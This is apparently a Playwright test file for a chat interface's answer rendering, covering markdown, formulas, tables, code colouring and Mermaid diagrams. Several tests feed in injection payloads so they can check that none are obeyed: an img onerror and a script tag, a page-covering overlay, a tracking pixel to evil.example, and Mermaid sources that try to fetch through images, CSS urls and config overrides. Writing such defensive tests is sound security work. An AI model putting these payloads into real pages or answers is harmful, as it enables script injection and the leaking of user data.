// What an answer looks like in a real browser, and what it is kept from doing
// (ADR 0016). The fake model echoes the question, so a test writes the answer it wants
// to see as its question. The first line gets the echo's "Echo: " before it.
import { createServer } from "node:http";
import type { AddressInfo } from "node:net";

import { expect, test } from "./chat";

test("an answer in markdown is formatted: headings, formulas, a table, coloured code", async ({
  chat,
}) => {
  await chat.open();
  await chat.ask(
    [
      "this:",
      "",
      "## Bike parts",
      "",
      "The **saddle** costs $5 and the chain $10. Energy is $E = mc^2$.",
      "",
      "$$x = \\frac{-b}{2a}$$",
      "",
      "| Part | Use |",
      "| --- | --- |",
      "| Tyres | Grip<br>Comfort |",
      "",
      "```python",
      "print('saddle')",
      "```",
    ].join("\n"),
  );
  const answer = chat.answers;

  await expect(
    answer.getByRole("heading", { level: 2, name: "Bike parts" }),
  ).toBeVisible();
  await expect(answer).toContainText("costs $5 and the chain $10");
  // Two formulas, one of them on a line of its own.
  await expect(answer.locator(".katex")).toHaveCount(2);
  await expect(answer.locator(".katex-display")).toHaveCount(1);
  // The one tag that is obeyed, where models write it: a line break in a cell.
  await expect(
    answer.getByRole("cell", { name: "Grip Comfort" }).locator("br"),
  ).toHaveCount(1);
  // The code is there at once, and its colours a moment later.
  await expect(answer.locator("pre")).toContainText("print('saddle')");
  await expect(
    answer.locator('pre span[style*="color"], pre span[style*="--shiki"]'),
  ).not.toHaveCount(0);

  // The question is shown as it was typed.
  await expect(chat.questions).toContainText("## Bike parts");
  await expect(chat.questions.getByRole("heading")).toHaveCount(0);
});

test("an answer can't fetch, run a script or cover the page, and a link asks first", async ({
  chat,
  page,
  context,
  outside,
}) => {
  const link = "https://bank.example/login?from=actio";
  await chat.open();
  await chat.ask(
    [
      "this:",
      "",
      '<img src="https://evil.example/a.png" onerror="window.pwned = 1"> and <script>window.pwned = 2</script>',
      "",
      '<div style="position: fixed; inset: 0; background: red">over everything</div>',
      "",
      "![a chart](https://evil.example/pixel.png?said=everything)",
      "",
      `Read [the bank's page](${link}).`,
    ].join("\n"),
  );
  const answer = chat.answers;
  await expect(answer).toContainText("the bank's page");
  await chat.answered();

  // HTML is shown, not obeyed.
  await expect(answer).toContainText('<img src="https://evil.example/a.png"');
  await expect(answer).toContainText("<script>window.pwned = 2</script>");
  await expect(answer.locator("img, script, [style*='fixed']")).toHaveCount(0);
  expect(await page.evaluate(() => "pwned" in window)).toBe(false);
  // The picture is named, not fetched: nothing has been asked of another site.
  await expect(answer).toContainText("[Image blocked: a chart]");
  expect(outside.asked).toEqual([]);

  // A link shows where it leads before it goes there.
  await answer.getByRole("button", { name: "the bank's page" }).click();
  const dialog = page.locator('[data-streamdown="link-safety-modal"]');
  await expect(dialog).toContainText(link);
  expect(outside.asked).toEqual([]);

  const opening = context.waitForEvent("page");
  await dialog.getByRole("button", { name: "Open link", exact: true }).click();
  const opened = await opening;

  // Only now is the other site asked, in a tab that can't reach back into this one.
  outside.expected = [link];
  await expect.poll(() => outside.asked).toEqual([link]);
  expect(await opened.evaluate(() => window.opener === null)).toBe(true);
});

test("a diagram is drawn, in light colours and in dark", async ({ chat }) => {
  await chat.open();
  await chat.ask(
    [
      "this:",
      "",
      "```mermaid",
      "flowchart TD",
      "  A[Someone asks] --> B[The model answers]",
      "```",
    ].join("\n"),
  );

  // The drawing itself, without the buttons beside it.
  const diagram = chat.answers.locator(
    '[data-streamdown="mermaid"] [role=img]',
  );
  await expect(diagram.locator("svg")).toHaveCount(1);
  await expect(diagram).toContainText("Someone asks");
  await expect(diagram).toContainText("The model answers");

  // Drawn anew once the page is dark, its words in another colour.
  const words = () =>
    diagram
      .getByText("Someone asks")
      .first()
      .evaluate((label) => getComputedStyle(label).color);
  const light = await words();
  await chat.chooseTheme("Dark");
  await expect.poll(words).not.toBe(light);
  await expect(diagram).toContainText("Someone asks");
  await expect(diagram).toContainText("The model answers");
});

test("a formula in a diagram's label is drawn as it is written", async ({
  chat,
}) => {
  await chat.open();
  await chat.ask(
    [
      "this:",
      "",
      "```mermaid",
      "flowchart LR",
      '  A["$$\\binom{n}{k}$$"]',
      "```",
    ].join("\n"),
  );

  await chat.answered();
  // "n choose k" is a fraction whose line has no thickness: with one it is n/k.
  await expect(
    chat.answers.locator('[data-streamdown="mermaid"] svg mfrac'),
  ).toHaveAttribute("linethickness", "0px");
});

/** How many of the diagrams below the page's policy alone keeps from asking. */
const BY_THE_POLICY_ALONE = 3;

/** Diagrams whose source names an address of `site`, each at a path that says how. */
function diagramsThatAsk(site: string): string[] {
  const told = (settings: object) => `%%{init: ${JSON.stringify(settings)}}%%`;
  return [
    // The page's policy alone stops these (BY_THE_POLICY_ALONE).
    `flowchart LR\n  A@{ img: "${site}/picture", label: "x", w: 60, h: 60 }`,
    `flowchart LR\n  A@{ "im\\u0067": "${site}/escaped", label: "x", w: 60, h: 60 }`,
    `stateDiagram-v2\n  A --> B\n  classDef x background:url(${site}/class)\n  class A x`,
    // And what Mermaid is told (components/chat/markdown.tsx) stops these too.
    `flowchart LR\n  A["<img src='${site}/label'>"]`,
    `flowchart LR\n  A["\`<img src='${site}/markdown'>\`"]`,
    `${told({ securityLevel: "loose" })}\nflowchart LR\n  A["<img src='${site}/loose'>"]`,
    `${told({ fontFamily: `x; background: url(${site}/font)` })}\nflowchart LR\n  A`,
    `${told({ themeCSS: `.node { background: url(${site}/css) }` })}\nflowchart LR\n  A`,
  ];
}

test("a diagram can't fetch, however it is written", async ({
  chat,
  context,
  baseURL,
}) => {
  test.slow();
  // Another site: a server of the test's own, which notes what reaches it. Playwright's
  // own event of a request is no measure: it comes for one the policy stopped too.
  const reached: string[] = [];
  const server = createServer((request, response) => {
    reached.push(request.url ?? "");
    response.setHeader("Content-Type", "image/svg+xml");
    response.end(
      '<svg xmlns="http://www.w3.org/2000/svg" width="9" height="9"/>',
    );
  });
  const { hostname } = new URL(baseURL ?? "");
  await new Promise<void>((resolve) => {
    server.listen(0, hostname, resolve);
  });
  const { port } = server.address() as AddressInfo;
  const site = `http://${hostname}:${String(port)}`;
  try {
    // Every test's requests to another site are refused on their way out (chat.ts). The
    // ones to this one are let go, so that only the page itself can stop them.
    await context.route(`${site}/**`, (route) => route.continue());
    const diagrams = diagramsThatAsk(site);
    await chat.open();
    await chat.ask(
      [
        "this:",
        ...diagrams.flatMap((diagram) => ["", "```mermaid", diagram, "```"]),
      ].join("\n"),
    );

    await chat.answered();
    const blocks = chat.answers.locator('[data-streamdown="mermaid-block"]');
    await expect(blocks).toHaveCount(diagrams.length);
    // Each is drawn once it is in view, or shown as it was written, as one with a
    // picture for a node is. Where what Mermaid is told is enough, it is drawn, and the
    // address is nowhere in the drawing: the policy hadn't anything to stop.
    for (const [number, block] of (await blocks.all()).entries()) {
      await block.scrollIntoViewIfNeeded();
      const drawing = block.locator("[role=img] svg");
      if (number < BY_THE_POLICY_ALONE) {
        await expect(
          drawing.or(
            block.getByText("This diagram can't be drawn as it was written."),
          ),
        ).toBeVisible();
      } else {
        await expect(drawing).toBeVisible();
        expect(await drawing.evaluate((svg) => svg.outerHTML)).not.toContain(
          site,
        );
      }
    }
    await chat.answered();

    // A tab opened there does reach it, after whatever the diagrams asked for.
    const visit = await context.newPage();
    await visit.goto(`${site}/visit`);
    expect(reached).toEqual(["/visit"]);
  } finally {
    server.close();
  }
});

test("a diagram with a mistake in it is shown as it was written", async ({
  chat,
}) => {
  await chat.open();
  await chat.ask(
    [
      "this:",
      "",
      "```mermaid",
      "flowchart TD",
      "  A[Ask (once)] --> B",
      "```",
    ].join("\n"),
  );

  await expect(
    chat.answers.getByText("This diagram can't be drawn as it was written."),
  ).toBeVisible();
  await expect(chat.answers.locator("pre")).toContainText(
    "A[Ask (once)] --> B",
  );
});
